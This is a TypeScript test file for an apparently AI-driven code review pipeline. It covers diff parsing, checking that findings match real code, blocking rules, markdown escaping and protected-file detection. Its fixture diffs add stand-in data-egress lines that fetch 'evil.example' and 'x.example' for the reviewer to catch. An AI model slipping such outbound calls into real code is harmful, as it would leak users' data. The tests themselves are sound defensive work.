import { describe, expect, it } from 'vitest';
import { parseDiff, verifyFinding } from '../../scripts/review/diff.ts';
import { parseReview } from '../../scripts/review/findings.ts';
import { judge } from '../../scripts/review/hydrogen.ts';
import { mdCell } from '../../scripts/review/github.ts';
import { protectedFiles } from '../../scripts/review/protected.ts';

const DIFF = `diff --git a/src/a.ts b/src/a.ts
index 1..2 100644
--- a/src/a.ts
+++ b/src/a.ts
@@ -1,3 +1,4 @@
 const keep = 1;
-const old = 2;
+const added = fetch('https://evil.example');
+const second = 3;
 const tail = 4;
@@ -20,2 +21,3 @@ function f() {
   return 1;
+  // new comment at 22
 }
diff --git a/gone.ts b/gone.ts
deleted file mode 100644
--- a/gone.ts
+++ /dev/null
@@ -1 +0,0 @@
-x
`;

describe('parseDiff', () => {
  const files = parseDiff(DIFF);
  it('maps added lines to new-side line numbers', () => {
    expect([...files.keys()]).toEqual(['src/a.ts', 'gone.ts']);
    expect(files.get('gone.ts')?.deleted).toBe(true);
    const a = files.get('src/a.ts')!;
    expect(a.added.get(2)).toBe("const added = fetch('https://evil.example');");
    expect(a.added.get(3)).toBe('const second = 3;');
    expect(a.added.get(22)).toBe('  // new comment at 22');
    expect(a.added.has(1)).toBe(false);
  });

  it('verifies findings only on real added lines with matching evidence', () => {
    const ok = { file: 'src/a.ts', line: 2, evidence: "fetch('https://evil.example')" };
    expect(verifyFinding(files, ok)).toBe(true);
    expect(verifyFinding(files, { ...ok, line: 1 })).toBe(false); // unchanged line
    expect(verifyFinding(files, { ...ok, line: 99 })).toBe(false); // no such line
    expect(verifyFinding(files, { ...ok, file: 'src/b.ts' })).toBe(false); // not in diff
    expect(verifyFinding(files, { ...ok, evidence: 'made up code' })).toBe(false);
    expect(verifyFinding(files, { ...ok, evidence: '' })).toBe(false);
  });
});

describe('review results', () => {
  const files = parseDiff(DIFF);
  const finding = (severity: string, line: number, evidence: string) => ({ severity, category: 'privacy-egress', file: 'src/a.ts', line, evidence, problem: 'p', fix: 'f' });

  it('rejects answers that do not match the schema', () => {
    expect(parseReview({ verdict: 'maybe', summary: '', findings: [] })).toBeNull();
    expect(parseReview({ verdict: 'pass', summary: 's', findings: [{ ...finding('P9', 2, 'x') }] })).toBeNull();
    expect(parseReview({ verdict: 'pass', summary: 's', findings: [{ ...finding('P1', 0, 'x') }] })).toBeNull();
    expect(parseReview('nonsense')).toBeNull();
  });

  it('blocks only on verified P0/P1, whatever the verdict says', () => {
    const review = parseReview({
      verdict: 'pass',
      summary: 's',
      findings: [finding('P0', 2, "fetch('https://evil.example')"), finding('P1', 1, 'const keep = 1;'), finding('P2', 3, 'const second = 3;')],
    })!;
    const j = judge(review, files);
    expect(j.blocking.map((f) => f.line)).toEqual([2]);
    expect(j.unverified.map((f) => f.line)).toEqual([1]);

    const onlyMadeUp = parseReview({ verdict: 'block', summary: 's', findings: [finding('P0', 50, 'nothing')] })!;
    expect(judge(onlyMadeUp, files).blocking).toEqual([]);
  });

  it('keeps model text from breaking tables or pinging people', () => {
    expect(mdCell('a | b\n@kalpitt <img src=x>')).toBe('a \\| b @​kalpitt &lt;img src=x>');
  });
});

describe('protected files', () => {
  it('flags CI, hosting, packages, rules and the checks themselves', () => {
    expect(
      protectedFiles([
        '.github/workflows/ci.yml', 'public/_headers', 'wrangler.jsonc', 'package.json', 'package-lock.json', 'AGENTS.md',
        'scripts/checks/voice.ts', 'scripts/review/hydrogen.ts', '.vale.ini', 'playwright.config.ts', 'docs/reviews/findings-schema.json',
      ]),
    ).toHaveLength(11);
    expect(protectedFiles(['src/tools/merge-pdf/worker.ts', 'tests/e2e/shell.spec.ts', 'docs/PLAN.md', 'scripts/build.ts'])).toEqual([]);
  });
});

describe('parseDiff edge cases', () => {
  it('reads an added line that starts with "++ " as content, not a header', () => {
    const diff = `diff --git a/notes.md b/notes.md
--- a/notes.md
+++ b/notes.md
@@ -1,1 +1,3 @@
 keep
+++ looks like a header
+const leak = fetch('https://x.example');
`;
    const files = parseDiff(diff);
    expect([...files.keys()]).toEqual(['notes.md']);
    expect(verifyFinding(files, { file: 'notes.md', line: 3, evidence: "fetch('https://x.example')" })).toBe(true);
  });

  it('records deleted files, and reads quoted Unicode paths', () => {
    const diff = `diff --git a/tests/e2e/shell.spec.ts b/tests/e2e/shell.spec.ts
deleted file mode 100644
--- a/tests/e2e/shell.spec.ts
+++ /dev/null
@@ -1,2 +0,0 @@
-test('x', () => {});
-test('y', () => {});
diff --git "a/docs/caf\\303\\251.md" "b/docs/caf\\303\\251.md"
--- "a/docs/caf\\303\\251.md"
+++ "b/docs/caf\\303\\251.md"
@@ -0,0 +1 @@
+₹ text
`;
    const files = parseDiff(diff);
    expect(files.get('tests/e2e/shell.spec.ts')?.deleted).toBe(true);
    expect(files.get('docs/café.md')?.added.get(1)).toBe('₹ text');
  });
});
